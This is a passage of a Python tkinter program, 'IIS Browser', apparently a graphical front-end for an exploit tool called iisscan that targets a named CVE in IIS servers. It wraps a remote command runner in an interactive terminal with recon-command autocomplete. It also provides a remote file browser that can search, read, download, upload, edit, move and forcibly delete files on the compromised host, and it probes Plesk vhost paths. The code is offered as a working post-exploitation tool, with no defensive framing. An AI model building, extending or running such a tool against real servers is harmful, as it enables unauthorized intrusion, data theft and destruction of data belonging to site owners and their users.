"""IIS Browser — GUI file browser and terminal for iisscan (CVE-2026-142748)."""

from __future__ import annotations

import argparse
import base64
import os
import re
import sys
import threading
import uuid
from typing import Callable, List, Optional, Tuple

try:
    import tkinter as tk
    from tkinter import ttk, messagebox, filedialog, simpledialog
except ImportError:
    print("[!] tkinter required. Install: sudo apt install python3-tk",
          file=sys.stderr)
    sys.exit(1)

try:
    from PIL import Image, ImageTk
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

from iisscan import (
    CommandHandlers, Config, NetworkError, Output,
    Prober, ShellRunner,
)

HISTORY_FILE = os.path.expanduser("~/.iisbrowser_history")

COMMON_COMMANDS = [
    'whoami', 'hostname', 'ipconfig', 'dir', 'cd', 'type', 'copy', 'move',
    'del', 'ren', 'md', 'rd', 'systeminfo', 'tasklist', 'net', 'sc', 'reg',
    'wmic', 'powershell', 'certutil', 'findstr', 'where', 'set', 'echo',
    'clear', 'cls', 'help', 'attrib', 'xcopy', 'robocopy', 'fc',
    'sort', 'more', 'find', 'tree', 'ver', 'chkdsk', 'defrag',
]


def parse_dir_line(line: str) -> Optional[dict]:
    parts = line.split()
    if len(parts) < 4:
        return None
    if not re.match(r'^\d{1,4}[\.\-\/]\d{1,2}[\.\-\/]\d{1,4}$', parts[0]):
        return None
    is_dir = False
    size = 0
    size_idx = None
    for i, part in enumerate(parts):
        if i < 2:
            continue
        if part == '<DIR>':
            is_dir = True
            size_idx = i
            break
        if re.match(r'^\d[\d\.,]*$', part):
            size = int(re.sub(r'[^\d]', '', part))
            size_idx = i
            break
    if size_idx is None:
        return None
    name = ' '.join(parts[size_idx + 1:])
    if not name or name in ('.', '..'):
        return None
    return {'name': name, 'is_dir': is_dir, 'size': size,
            'date': ' '.join(parts[:2])}


def parse_dir_output(text: str) -> List[dict]:
    entries = []
    for line in text.splitlines():
        entry = parse_dir_line(line)
        if entry:
            entries.append(entry)
    return entries


def is_good_dir_output(out: str) -> bool:
    if not out:
        return False
    for bad_msg in ('File Not Found', 'Access is denied',
                    'The system cannot find'):
        if bad_msg in out:
            return False
    return True


def detect_file_type(filename: str) -> str:
    ext = filename.rsplit('.', 1)[-1].lower() if '.' in filename else ''
    text_exts = {'txt', 'log', 'md', 'csv', 'xml', 'json', 'html', 'htm',
                 'css', 'js', 'php', 'asp', 'aspx', 'py', 'rb', 'ini',
                 'conf', 'config', 'bat', 'cmd', 'ps1', 'sql', 'yml', 'yaml',
                 'xhtml', 'jsp', 'sh', 'env', 'htaccess', 'backup', 'bak',
                 'old', 'orig', 'save', 'tmp', 'lst', 'nfo', 'readme'}
    image_exts = {'jpg', 'jpeg', 'png', 'gif', 'bmp', 'ico', 'webp'}
    if ext in text_exts:
        return 'text'
    if ext in image_exts:
        return 'image'
    if ext == 'pdf':
        return 'pdf'
    if ext in {'zip', 'rar', '7z', 'tar', 'gz', 'bz2'}:
        return 'archive'
    if ext in {'exe', 'dll', 'sys', 'msi', 'com', 'scr', 'ocx', 'cab'}:
        return 'binary'
    return 'unknown'


def hexdump(data: bytes, width: int = 16) -> str:
    lines = []
    for i in range(0, min(len(data), 4096), width):
        chunk = data[i:i + width]
        hex_str = ' '.join(f'{b:02x}' for b in chunk)
        ascii_str = ''.join(chr(b) if 32 <= b < 127 else '.' for b in chunk)
        lines.append(f'{i:08x}  {hex_str:<{width * 3}}  {ascii_str}')
    if len(data) > 4096:
        lines.append(f'... ({len(data) - 4096} more bytes)')
    return '\n'.join(lines)


def detect_start_path(backend: "Backend", landing: str) -> str:
    ok, out, err, status, _, _, _, _ = backend.run(landing, 'set')
    if not ok:
        return 'C:\\'
    env = {}
    for line in out.splitlines():
        if '=' in line:
            k, v = line.split('=', 1)
            env[k.strip()] = v.strip()

    app_pool = env.get('APP_POOL_ID', '')
    vhosts = env.get('plesk_vhosts', 'C:\\vhosts\\').strip('\\/') or 'C:\\vhosts'
    domain = None
    if app_pool:
        match = re.match(r'^([^(]+)', app_pool)
        if match:
            domain = match.group(1).strip()

    candidates: List[str] = []
    if domain:
        candidates.append(f'{vhosts}\\{domain}\\httpdocs')
        candidates.append(f'{vhosts}\\{domain}')
    candidates.extend([vhosts, 'C:\\inetpub\\vhosts',
                       'C:\\inetpub\\wwwroot', 'C:\\'])

    for path in candidates:
        ok, out, err, status, _, _, _, _ = backend.run(
            landing, f'dir /a "{path}"')
        if ok and is_good_dir_output(out) and parse_dir_output(out):
            return path
    return 'C:\\'


class Backend:
    """Encapsulates Prober + ShellRunner for a target."""

    def __init__(self, args: argparse.Namespace):
        self.args = args
        self.prober = Prober(args)
        self.runner = ShellRunner(args, self.prober)

    def run(self, landing: str, command: str
            ) -> Tuple[bool, str, str, str, int, int, str, Optional[str]]:
        return self.runner.run_once([landing], command)

    def targets(self) -> List[str]:
        return self.prober._resolve_targets()


class TerminalPanel:
    """Interactive terminal with autocomplete and history."""

    def __init__(self, parent, backend: Backend, landing: str,
                 initial_cwd: Optional[str] = None):
        self.backend = backend
        self.landing = landing
        self.cwd = initial_cwd
        self.history = self._load_history()
        self.history_idx = len(self.history)
        self.busy = False
        self.frame = tk.Frame(parent, bg='#0c0c0c')
        self._build_ui()
        self._welcome()

    def _load_history(self) -> List[str]:
        try:
            with open(HISTORY_FILE, 'r', encoding='utf-8') as f:
                return [line.rstrip('\n') for line in f if line.strip()]
        except OSError:
            return []

    def _save_history(self) -> None:
        try:
            with open(HISTORY_FILE, 'w', encoding='utf-8') as f:
                for line in self.history[-500:]:
                    f.write(line + '\n')
        except OSError:
            pass

    def _build_ui(self) -> None:
        header = tk.Frame(self.frame, bg='#1a1a1a')
        header.pack(fill='x')
        self.header_label = tk.Label(
            header, text='● Terminal',
            bg='#1a1a1a', fg='#00ff00',
            font=('Courier', 10, 'bold'), anchor='w', padx=8, pady=4)
        self.header_label.pack(fill='x')

        out_frame = tk.Frame(self.frame, bg='#0c0c0c')
        out_frame.pack(fill='both', expand=True)
        self.output = tk.Text(
            out_frame, wrap='word', font=('Courier', 10),
            bg='#0c0c0c', fg='#00ff00', insertbackground='#00ff00',
            relief='flat', borderwidth=0, padx=6, pady=6)
        vsb = tk.Scrollbar(out_frame, orient='vertical',
                           command=self.output.yview)
        self.output.config(yscrollcommand=vsb.set)
        vsb.pack(side='right', fill='y')
        self.output.pack(side='left', fill='both', expand=True)
        self.output.tag_config('cmd', foreground='#00bfff')
        self.output.tag_config('err', foreground='#ff5555')
        self.output.tag_config('warn', foreground='#ffcc00')
        self.output.tag_config('ok', foreground='#00ff00')
        self.output.tag_config('dim', foreground='#666666')

        self.output.bind('<Key>', self._output_key_block)
        self.output.bind('<Button-3>', self._output_right_click)
        self.output.bind('<ButtonRelease-1>', self._on_output_release)

        in_frame = tk.Frame(self.frame, bg='#0c0c0c')
        in_frame.pack(fill='x', padx=4, pady=4)
        self.prompt_label = tk.Label(
            in_frame, text='iisbrowser> ', bg='#0c0c0c', fg='#00ff00',
            font=('Courier', 10, 'bold'))
        self.prompt_label.pack(side='left')

        self.input = tk.Entry(
            in_frame, font=('Courier', 10),
            bg='#1a1a1a', fg='#00ff00', insertbackground='#00ff00',
            relief='solid', borderwidth=1, highlightthickness=1,
            highlightbackground='#444444', highlightcolor='#00ff00')
        self.input.pack(side='left', fill='x', expand=True)
        self.input.bind('<Return>', self.on_enter)
        self.input.bind('<KP_Enter>', self.on_enter)
        self.input.bind('<Tab>', self.on_tab)
        self.input.bind('<Up>', self.on_up)
        self.input.bind('<Down>', self.on_down)
        self.input.bind('<Control-l>', lambda e: self._clear())
        self.input.bind('<Control-u>', lambda e: self.input.delete(0, 'end'))
        self.input.bind('<Button-3>', self._input_right_click)

    def _welcome(self) -> None:
        self._append('IIS Browser Terminal\n', tag='warn')
        self._append('  - type a command and press Enter\n', tag='dim')
        self._append('  - Tab          — autocomplete command\n', tag='dim')
        self._append('  - Up/Down      — command history\n', tag='dim')
        self._append('  - Ctrl+L       — clear screen\n', tag='dim')
        self._append('  - Right-click  — Copy / Paste menu\n', tag='dim')
        self._append('  - Drag to select text, then right-click\n', tag='dim')
        self._append('  - cd <path>    — change directory\n\n', tag='dim')

    def focus(self) -> None:
        self.input.focus_set()

    def set_cwd(self, path: str) -> None:
        if path and path != self.cwd:
            self.cwd = path
            self._prompt_refresh()

    def _prompt_refresh(self) -> None:
        if self.cwd:
            self.prompt_label.config(text=f'{self.cwd}> ')
        else:
            self.prompt_label.config(text='iisbrowser> ')

    def _append(self, text: str, tag: Optional[str] = None) -> None:
        if tag:
            self.output.insert('end', text, tag)
        else:
            self.output.insert('end', text)
        self.output.see('end')

    def _clear(self) -> None:
        self.output.delete('1.0', 'end')

    def _output_key_block(self, event):
        if event.state & 0x4:
            key = event.keysym.lower()
            if key == 'c':
                self._output_copy()
                return 'break'
            if key == 'a':
                self._output_select_all()
                return 'break'
        return 'break'

    def _on_output_release(self, event):
        if not self.output.tag_ranges('sel'):
            self.input.focus_set()

    def _output_right_click(self, event):
        menu = tk.Menu(self.output, tearoff=0,
                       bg='#2b2b2b', fg='#ddd',
                       activebackground='#094771', activeforeground='white')
        has_sel = bool(self.output.tag_ranges('sel'))
        menu.add_command(
            label='Copy',
            command=self._output_copy,
            state='normal' if has_sel else 'disabled')
        menu.add_separator()
        menu.add_command(label='Select All', command=self._output_select_all)
        try:
            menu.tk_popup(event.x_root, event.y_root)
        finally:
            menu.grab_release()

    def _output_copy(self) -> None:
        try:
            sel = self.output.get('sel.first', 'sel.last')
            self.clipboard_clear()
            self.clipboard_append(sel)
        except tk.TclError:
            pass

    def _output_select_all(self) -> None:
        self.output.tag_add('sel', '1.0', 'end')

    def _input_right_click(self, event):
        menu = tk.Menu(self.input, tearoff=0,
                       bg='#2b2b2b', fg='#ddd',
                       activebackground='#094771', activeforeground='white')
        has_sel = self.input.selection_present()
        menu.add_command(
            label='Cut', command=self._input_cut,
            state='normal' if has_sel else 'disabled')
        menu.add_command(
            label='Copy', command=self._input_copy,
            state='normal' if has_sel else 'disabled')
        menu.add_command(label='Paste', command=self._input_paste)
        menu.add_separator()
        menu.add_command(label='Select All', command=self._input_select_all)
        menu.add_command(label='Clear', command=self._input_clear)
        try:
            menu.tk_popup(event.x_root, event.y_root)
        finally:
            menu.grab_release()

    def _input_cut(self) -> None:
        try:
            sel = self.input.selection_get()
            self.clipboard_clear()
            self.clipboard_append(sel)
            self.input.delete('sel.first', 'sel.last')
        except tk.TclError:
            pass

    def _input_copy(self) -> None:
        try:
            self.clipboard_clear()
            self.clipboard_append(self.input.selection_get())
        except tk.TclError:
            pass

    def _input_paste(self) -> None:
        try:
            text = self.clipboard_get()
            pos = self.input.index('insert')
            self.input.insert(pos, text)
        except tk.TclError:
            pass

    def _input_select_all(self) -> None:
        self.input.select_range(0, 'end')
        self.input.icursor('end')

    def _input_clear(self) -> None:
        self.input.delete(0, 'end')

    def on_tab(self, event):
        text = self.input.get()
        if not text or ' ' in text:
            return 'break'
        matches = [c for c in COMMON_COMMANDS if c.startswith(text)]
        if len(matches) == 1:
            self.input.delete(0, 'end')
            self.input.insert(0, matches[0] + ' ')
        elif len(matches) > 1:
            self._append('\n' + '  '.join(matches) + '\n', tag='dim')
        return 'break'

    def on_enter(self, event):
        if self.busy:
            return 'break'
        cmd = self.input.get().strip()
        self.input.delete(0, 'end')
        if not cmd:
            return 'break'
        self.history.append(cmd)
        self.history_idx = len(self.history)
        self._save_history()

        prompt = f'{self.cwd}> ' if self.cwd else 'iisbrowser> '
        self._append(prompt, tag='cmd')
        self._append(cmd + '\n', tag='cmd')

        low = cmd.lower()
        if low in ('clear', 'cls'):
            self._clear()
            return 'break'
        if low in ('exit', 'quit'):
            self._append('(close the window with X)\n', tag='warn')
            return 'break'
        if low == 'help':
            self._welcome()
            return 'break'

        if low == 'cd' or low.startswith('cd '):
            arg = cmd[2:].strip() or '.'
            if arg.startswith('"') and arg.endswith('"'):
                arg = arg[1:-1]
            if self.cwd:
                full = f'cd /d "{self.cwd}" && cd /d "{arg}" && cd'
            else:
                full = f'cd /d "{arg}" && cd'
            self._run(full, is_cd=True)
            return 'break'

        full = cmd if not self.cwd else f'cd /d "{self.cwd}" && {cmd}'
        self._run(full, is_cd=False)
        return 'break'

    def _run(self, full_cmd: str, is_cd: bool = False) -> None:
        self.busy = True
        self.input.config(state='disabled')
        self.header_label.config(text='● Terminal  (running...)',
                                 fg='#ffcc00')

        def worker():
            try:
                ok, out, err, status, tried, viable, body, hit = (
                    self.backend.run(self.landing, full_cmd))
                self.frame.after(0, lambda: self._on_result(
                    ok, out, err, status, is_cd))
            except Exception as e:
                self.frame.after(0, lambda: self._on_result(
                    False, '', str(e), 'exception', is_cd))

        threading.Thread(target=worker, daemon=True).start()

    def _on_result(self, ok: bool, out: str, err: str, status: str,
                   is_cd: bool) -> None:
        self.busy = False
        self.input.config(state='normal')
        self.input.focus_set()
        self.header_label.config(text='● Terminal', fg='#00ff00')

        if ok:
            if is_cd:
                out_stripped = out.strip()
                if out_stripped:
                    last_line = out_stripped.splitlines()[-1]
                    if ('cannot find' not in last_line.lower()
                            and 'system cannot' not in last_line.lower()
                            and '\\' in last_line):
                        self.cwd = last_line
                        self._prompt_refresh()
                        self._append(self.cwd + '\n', tag='ok')
                    else:
                        self._append('(cd failed)\n', tag='warn')
                        if err.strip():
                            self._append(err.rstrip() + '\n', tag='err')
                else:
                    self._append('(cd failed)\n', tag='warn')
                    if err.strip():
                        self._append(err.rstrip() + '\n', tag='err')
            else:
                if out:
                    self._append(out.rstrip() + '\n')
                if err:
                    self._append(err.rstrip() + '\n', tag='err')
                if not out and not err:
                    self._append('(no output)\n', tag='warn')
        else:
            self._append(f'[failed: {status}]\n', tag='err')
            if err:
                self._append(err.rstrip() + '\n', tag='err')

    def on_up(self, event):
        if not self.history:
            return 'break'
        self.history_idx = max(0, self.history_idx - 1)
        self.input.delete(0, 'end')
        self.input.insert(0, self.history[self.history_idx])
        return 'break'

    def on_down(self, event):
        if self.history_idx < len(self.history) - 1:
            self.history_idx += 1
            self.input.delete(0, 'end')
            self.input.insert(0, self.history[self.history_idx])
        else:
            self.history_idx = len(self.history)
            self.input.delete(0, 'end')
        return 'break'

class FileTreeView(ttk.Frame):
    """Remote file browser widget."""

    def __init__(self, parent, backend: Backend, landing: str,
                 start_path: str, on_path_change: Optional[Callable] = None):
        super().__init__(parent)
        self.backend = backend
        self.landing = landing
        self.current_path = start_path
        self.history: List[str] = []
        self.forward: List[str] = []
        self.cache: dict = {}
        self.on_path_change = on_path_change
        self._build_ui()
        self._load(start_path, use_cache=False)

    def _build_ui(self) -> None:
        self.status_var = tk.StringVar(value='Ready')
        status_label = tk.Label(
            self, textvariable=self.status_var, anchor='w',
            bg='#007acc', fg='white', padx=8, pady=3)
        status_label.pack(side='bottom', fill='x')

        tb = tk.Frame(self, bg='#2b2b2b')
        tb.pack(side='top', fill='x')
        btn = {'bg': '#3c3f41', 'fg': '#ddd', 'relief': 'flat',
               'padx': 6, 'pady': 3, 'activebackground': '#4b4f52'}

        tk.Button(tb, text='←', width=3, command=self.go_back,
                  **btn).pack(side='left', padx=1, pady=2)
        tk.Button(tb, text='→', width=3, command=self.go_forward,
                  **btn).pack(side='left', padx=1, pady=2)
        tk.Button(tb, text='↑', width=3, command=self.go_up,
                  **btn).pack(side='left', padx=1, pady=2)
        tk.Button(tb, text='⟳', width=3, command=self.refresh,
                  **btn).pack(side='left', padx=1, pady=2)

        self.path_var = tk.StringVar(value=self.current_path)
        entry = tk.Entry(tb, textvariable=self.path_var,
                         font=('Courier', 10), bg='#1e1e1e', fg='#ddd',
                         insertbackground='white')
        entry.pack(side='left', fill='x', expand=True, padx=4, pady=2)
        entry.bind('<Return>', lambda e: self.go_to(self.path_var.get()))

        tk.Button(tb, text='Go',
                  command=lambda: self.go_to(self.path_var.get()),
                  **btn).pack(side='left', padx=1, pady=2)

        sb = tk.Frame(self, bg='#2b2b2b')
        sb.pack(side='top', fill='x')
        tk.Label(sb, text='🔍', bg='#2b2b2b', fg='#ddd',
                 font=('Segoe UI', 11)).pack(side='left', padx=4)
        self.search_var = tk.StringVar()
        se = tk.Entry(sb, textvariable=self.search_var,
                      font=('Courier', 10), bg='#1e1e1e', fg='#ddd',
                      insertbackground='white')
        se.pack(side='left', fill='x', expand=True, padx=4, pady=2)
        se.bind('<Return>', lambda e: self._on_search())
        self.search_entry = se

        tk.Button(sb, text='Search', command=self._on_search,
                  **btn).pack(side='left', padx=1, pady=2)
        tk.Button(sb, text='Clear', command=self._clear_search,
                  **btn).pack(side='left', padx=1, pady=2)

        style = ttk.Style()
        try:
            style.theme_use('clam')
        except tk.TclError:
            pass
        style.configure('TFrame', background='#1e1e1e')
        style.configure('TNotebook', background='#1e1e1e', borderwidth=0)
        style.configure('TNotebook.Tab', background='#2b2b2b',
                        foreground='#ddd', padding=[10, 4])
        style.map('TNotebook.Tab',
                  background=[('selected', '#1e1e1e')])
        style.layout('Treeview',
                     [('Treeview.treearea', {'sticky': 'nswe'})])
        style.configure('Treeview', background='#1e1e1e',
                        foreground='#ddd', fieldbackground='#1e1e1e',
                        rowheight=24, borderwidth=0)
        style.configure('Treeview.Heading', background='#3c3f41',
                        foreground='#ddd', borderwidth=0)
        style.map('Treeview', background=[('selected', '#094771')])

        container = tk.Frame(self, bg='#1e1e1e')
        container.pack(side='top', fill='both', expand=True)

        columns = ('size', 'type', 'date')
        self.tree = ttk.Treeview(container, columns=columns,
                                 show='tree headings',
                                 selectmode='extended')
        self.tree.heading('#0', text='Name')
        self.tree.heading('size', text='Size')
        self.tree.heading('type', text='Type')
        self.tree.heading('date', text='Date')
        self.tree.column('#0', width=300, stretch=True)
        self.tree.column('size', width=90, anchor='e')
        self.tree.column('type', width=60, anchor='center')
        self.tree.column('date', width=130)

        vsb = tk.Scrollbar(container, orient='vertical',
                           command=self.tree.yview, bg='#3c3f41')
        self.tree.config(yscrollcommand=vsb.set)
        self.tree.pack(side='left', fill='both', expand=True)
        vsb.pack(side='right', fill='y')

        self.tree.bind('<Double-1>', self.on_double_click)
        self.tree.bind('<Return>', self.on_double_click)
        self.tree.bind('<BackSpace>', lambda e: self.go_up())
        self.tree.bind('<Button-3>', self._on_right_click)

        self.menu = tk.Menu(self, tearoff=0, bg='#2b2b2b', fg='#ddd',
                            activebackground='#094771',
                            activeforeground='white')
        self.menu.add_command(label='Open / Preview', command=self._menu_open)
        self.menu.add_command(label='Edit', command=self._menu_edit)
        self.menu.add_separator()
        self.menu.add_command(label='Download', command=self._menu_download)
        self.menu.add_command(label='Upload here...',
                              command=self._menu_upload)
        self.menu.add_separator()
        self.menu.add_command(label='Copy path',
                              command=self._menu_copy_path)
        self.menu.add_command(label='Copy to...', command=self._menu_copy_to)
        self.menu.add_command(label='Move to...', command=self._menu_move_to)
        self.menu.add_separator()
        self.menu.add_command(label='Rename', command=self._menu_rename)
        self.menu.add_command(label='Delete', command=self._menu_delete)
        self.menu.add_separator()
        self.menu.add_command(label='New folder...',
                              command=self._menu_new_folder)
        self.menu.add_command(label='New file...',
                              command=self._menu_new_file)

    def _run(self, command: str, callback: Callable) -> None:
        def worker():
            try:
                ok, out, err, status, tried, viable, body, hit = (
                    self.backend.run(self.landing, command))
                self.after(0, lambda: callback(ok, out, err, status))
            except Exception as e:
                self.after(0, lambda: callback(False, '', str(e), 'error'))
        threading.Thread(target=worker, daemon=True).start()

    def _load(self, path: str, use_cache: bool = True) -> None:
        if use_cache and path in self.cache:
            self._display(path, self.cache[path])
            return
        self.current_path = path
        self.path_var.set(path)
        self.status_var.set(f'Loading {path} ...')
        for item in self.tree.get_children():
            self.tree.delete(item)
        self._run(f'dir /a "{path}"',
                  lambda ok, out, err, status:
                  self._on_dir(ok, out, err, status, path))

    def _on_dir(self, ok: bool, out: str, err: str, status: str,
                path: str) -> None:
        if not ok:
            self.status_var.set(f'Error: {status}')
            return
        if not is_good_dir_output(out):
            self.status_var.set(f'{path} — not accessible')
            return
        entries = parse_dir_output(out)
        entries.sort(key=lambda e: (not e['is_dir'], e['name'].lower()))
        self.cache[path] = entries
        self._display(path, entries)

    def _display(self, path: str, entries: List[dict]) -> None:
        self.current_path = path
        self.path_var.set(path)
        for item in self.tree.get_children():
            self.tree.delete(item)
        for entry in entries:
            icon = '📁' if entry['is_dir'] else '📄'
            size_str = ('' if entry['is_dir']
                        else f"{entry['size']:,}".replace(',', '.'))
            type_str = 'Folder' if entry['is_dir'] else 'File'
            self.tree.insert('', 'end',
                             text=f"{icon} {entry['name']}",
                             values=(size_str, type_str, entry['date']))
        self.status_var.set(f'{path} — {len(entries)} items')
        if self.on_path_change:
            self.on_path_change(path)

    def on_double_click(self, event) -> None:
        sel = self.tree.selection()
        if not sel:
            return
        item = sel[0]
        values = self.tree.item(item, 'values')

        if values[1] == 'Result':
            self._preview(values[2])
            return

        text = self.tree.item(item, 'text')
        name = text.split(' ', 1)[1] if ' ' in text else text
        is_dir = values[1] == 'Folder'
        full = self.current_path.rstrip('\\') + '\\' + name

        if is_dir:
            self.history.append(self.current_path)
            self.forward.clear()
            self._load(full, use_cache=False)
        else:
            self._preview(full)

    def go_back(self) -> None:
        if not self.history:
            return
        self.forward.append(self.current_path)
        self._load(self.history.pop())

    def go_forward(self) -> None:
        if not self.forward:
            return
        self.history.append(self.current_path)
        self._load(self.forward.pop())

    def go_up(self) -> None:
        path = self.current_path.rstrip('\\')
        if '\\' not in path:
            return
        parent = path.rsplit('\\', 1)[0]
        if len(parent) == 2 and parent[1] == ':':
            parent += '\\'
        self.history.append(self.current_path)
        self.forward.clear()
        self._load(parent, use_cache=False)

    def go_to(self, path: str) -> None:
        path = path.strip()
        if path:
            self.history.append(self.current_path)
            self.forward.clear()
            self._load(path, use_cache=False)

    def refresh(self) -> None:
        self.cache.pop(self.current_path, None)
        self._load(self.current_path, use_cache=False)

    def _on_search(self) -> None:
        pattern = self.search_var.get().strip()
        if not pattern:
            return
        if '*' not in pattern and '?' not in pattern:
            pattern = f'*{pattern}*'
        self.status_var.set(f'Searching {pattern} ...')
        cmd = f'where /r "{self.current_path}" "{pattern}" 2>nul'
        self._run(cmd, self._on_search_result)

    def _on_search_result(self, ok: bool, out: str, err: str,
                          status: str) -> None:
        if not ok:
            self.status_var.set(f'Search failed: {status}')
            return
        lines = [line.strip() for line in out.splitlines() if line.strip()]
        if not lines:
            self.status_var.set('Search: no results')
            return
        for item in self.tree.get_children():
            self.tree.delete(item)
        for line in lines[:500]:
            name = line.rsplit('\\', 1)[-1]
            self.tree.insert('', 'end', text=f'🔎 {name}',
                             values=('', 'Result', line))
        self.status_var.set(
            f'Search: {len(lines)} results (double-click = open preview)')

    def _clear_search(self) -> None:
        self.search_var.set('')
        self.refresh()

    def _get_selected_paths(self) -> List[str]:
        paths = []
        for item in self.tree.selection():
            text = self.tree.item(item, 'text')
            name = text.split(' ', 1)[1] if ' ' in text else text
            values = self.tree.item(item, 'values')
            if values[1] == 'Result':
                paths.append(values[2])
            else:
                paths.append(self.current_path.rstrip('\\') + '\\' + name)
        return paths

    def _on_right_click(self, event) -> None:
        item = self.tree.identify_row(event.y)
        if item and item not in self.tree.selection():
            self.tree.selection_set(item)
        self.menu.tk_popup(event.x_root, event.y_root)

    def _menu_open(self) -> None:
        paths = self._get_selected_paths()
        if paths:
            self._preview(paths[0])

    def _menu_edit(self) -> None:
        paths = self._get_selected_paths()
        if paths:
            self._edit_file(paths[0])

    def _menu_download(self) -> None:
        for p in self._get_selected_paths():
            self._download(p)

    def _menu_upload(self) -> None:
        self._upload_dialog()

    def _menu_copy_path(self) -> None:
        paths = self._get_selected_paths()
        if paths:
            self.clipboard_clear()
            self.clipboard_append('\n'.join(paths))
            self.status_var.set(f'Copied {len(paths)} path(s)')

    def _menu_copy_to(self) -> None:
        paths = self._get_selected_paths()
        if not paths:
            return
        dest = simpledialog.askstring('Copy to', 'Destination folder:',
                                      initialvalue=self.current_path)
        if not dest:
            return
        for p in paths:
            self._run(f'copy /y "{p}" "{dest}"',
                      lambda ok, out, err, s, p=p:
                      self.status_var.set(
                          f'Copied {os.path.basename(p)}'
                          if ok else f'Copy failed: {s}'))

    def _menu_move_to(self) -> None:
        paths = self._get_selected_paths()
        if not paths:
            return
        dest = simpledialog.askstring('Move to', 'Destination folder:',
                                      initialvalue=self.current_path)
        if not dest:
            return
        if not messagebox.askyesno(
                'Move', f'Move {len(paths)} item(s) to:\n{dest}?'):
            return
        for p in paths:
            self._run(f'move /y "{p}" "{dest}"',
                      lambda ok, out, err, s, p=p:
                      self.status_var.set(
                          f'Moved {os.path.basename(p)}'
                          if ok else f'Move failed: {s}'))

    def _menu_rename(self) -> None:
        paths = self._get_selected_paths()
        if len(paths) != 1:
            messagebox.showinfo('Rename', 'Select exactly one item')
            return
        old = paths[0]
        new_name = simpledialog.askstring(
            'Rename', f'New name for:\n{old}',
            initialvalue=old.rsplit('\\', 1)[-1])
        if not new_name:
            return

        def on_done(ok, out, err, s):
            self.status_var.set('Renamed' if ok else f'Rename failed: {s}')
            if ok:
                self.refresh()

        self._run(f'ren "{old}" "{new_name}"', on_done)

    def _menu_delete(self) -> None:
        paths = self._get_selected_paths()
        if not paths:
            return
        if not messagebox.askyesno(
                'Delete',
                f'Delete {len(paths)} item(s)?\n\n' + '\n'.join(paths[:10])):
            return
        is_dir = any(
            self.tree.item(s, 'values')[1] == 'Folder'
            for s in self.tree.selection())

        def make_callback(name):
            def on_done(ok, out, err, s):
                if ok:
                    self.status_var.set(f'Deleted {name}')
                    self.refresh()
                else:
                    self.status_var.set(f'Delete failed: {s}')
            return on_done

        for p in paths:
            cmd = f'rd /s /q "{p}"' if is_dir else f'del /f /q "{p}"'
            self._run(cmd, make_callback(os.path.basename(p)))

    def _menu_new_folder(self) -> None:
        name = simpledialog.askstring('New folder', 'Folder name:')
        if not name:
            return
        path = self.current_path.rstrip('\\') + '\\' + name

        def on_done(ok, out, err, s):
            self.status_var.set('Created' if ok else f'Failed: {s}')
            if ok:
                self.refresh()

        self._run(f'md "{path}"', on_done)

    def _menu_new_file(self) -> None:
        win = tk.Toplevel(self)
        win.title('New file')
        win.geometry('900x650')
        win.configure(bg='#1e1e1e')

        tb = tk.Frame(win, bg='#2b2b2b')
        tb.pack(fill='x')
        tk.Label(tb, text='Filename:', bg='#2b2b2b', fg='#ddd',
                 font=('Courier', 10, 'bold')).pack(side='left',
                                                    padx=8, pady=4)

        name_var = tk.StringVar()
        name_entry = tk.Entry(tb, textvariable=name_var,
                              font=('Courier', 10), bg='#1e1e1e',
                              fg='#ddd', insertbackground='white',
                              relief='solid', borderwidth=1)
        name_entry.pack(side='left', fill='x', expand=True, padx=4, pady=2)

        tk.Label(tb, text=f'📁 {self.current_path}',
                 bg='#2b2b2b', fg='#888',
                 font=('Courier', 9)).pack(side='right', padx=8, pady=4)

        frame = tk.Frame(win, bg='#1e1e1e')
        frame.pack(fill='both', expand=True)
        text = tk.Text(frame, wrap='none', font=('Courier', 10),
                       bg='#1e1e1e', fg='#d4d4d4', insertbackground='white')
        vsb = tk.Scrollbar(frame, orient='vertical', command=text.yview)
        hsb = tk.Scrollbar(frame, orient='horizontal', command=text.xview)
        text.config(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        vsb.pack(side='right', fill='y')
        hsb.pack(side='bottom', fill='x')
        text.pack(side='left', fill='both', expand=True)

        status = tk.Label(win,
                          text='Enter filename and content, then click Save',
                          anchor='w', bg='#007acc', fg='white',
                          padx=8, pady=3)
        status.pack(fill='x', side='bottom')

        def do_save():
            name = name_var.get().strip()
            if not name:
                messagebox.showwarning('New file', 'Please enter a filename')
                name_entry.focus_set()
                return
            content = text.get('1.0', 'end-1c')
            path = self.current_path.rstrip('\\') + '\\' + name
            status.config(text=f'Checking {name}...')

            def after_check(ok, out, err, s):
                if not ok:
                    status.config(text=f'Check failed: {s}')
                    return
                if 'YES' in out:
                    if not messagebox.askyesno(
                            'New file',
                            f'{name} already exists.\nOverwrite?'):
                        status.config(text='Cancelled')
                        return
                win.destroy()
                self._upload_content(path, content)
                self.status_var.set(
                    f'Saving {name} ({len(content)} chars)...')

            self._run(f'if exist "{path}" (echo YES) else (echo NO)',
                      after_check)

        tk.Button(tb, text='💾 Save', command=do_save,
                  bg='#2d7d2d', fg='white', relief='flat',
                  padx=12, pady=4).pack(side='right', padx=4, pady=2)
        tk.Button(tb, text='Cancel', command=win.destroy,
                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=12, pady=4).pack(side='right', padx=2, pady=2)
        name_entry.focus_set()

    def _preview(self, path: str) -> None:
        ftype = detect_file_type(path.rsplit('\\', 1)[-1])
        self.status_var.set(f'Loading preview: {path} ...')
        if ftype == 'image' and HAS_PIL:
            self._preview_image(path)
        elif ftype == 'pdf':
            self._preview_pdf_info(path)
        elif ftype == 'binary':
            self._preview_binary(path)
        else:
            self._preview_text(path)

    def _preview_text(self, path: str) -> None:
        self._run(f'type "{path}"',
                  lambda ok, out, err, s:
                  self._show_text_window(ok, out, err, s, path))

    def _show_text_window(self, ok: bool, out: str, err: str, status: str,
                          path: str) -> None:
        self.status_var.set('Ready')
        if not ok:
            if messagebox.askyesno(
                    'Error',
                    f'Cannot read as text ({status}).\n\nDownload instead?'):
                self._download(path)
            return
        self._make_text_window(path, out)

    def _make_text_window(self, path: str, content: str) -> None:
        win = tk.Toplevel(self)
        win.title(path)
        win.geometry('900x650')
        win.configure(bg='#1e1e1e')
        tb = tk.Frame(win, bg='#2b2b2b')
        tb.pack(fill='x')
        tk.Label(tb, text=path, anchor='w', bg='#2b2b2b', fg='#ddd',
                 font=('Courier', 9)).pack(side='left', fill='x',
                                            expand=True, padx=8, pady=4)
        tk.Button(tb, text='Edit',
                  command=lambda: (win.destroy(), self._edit_file(path)),
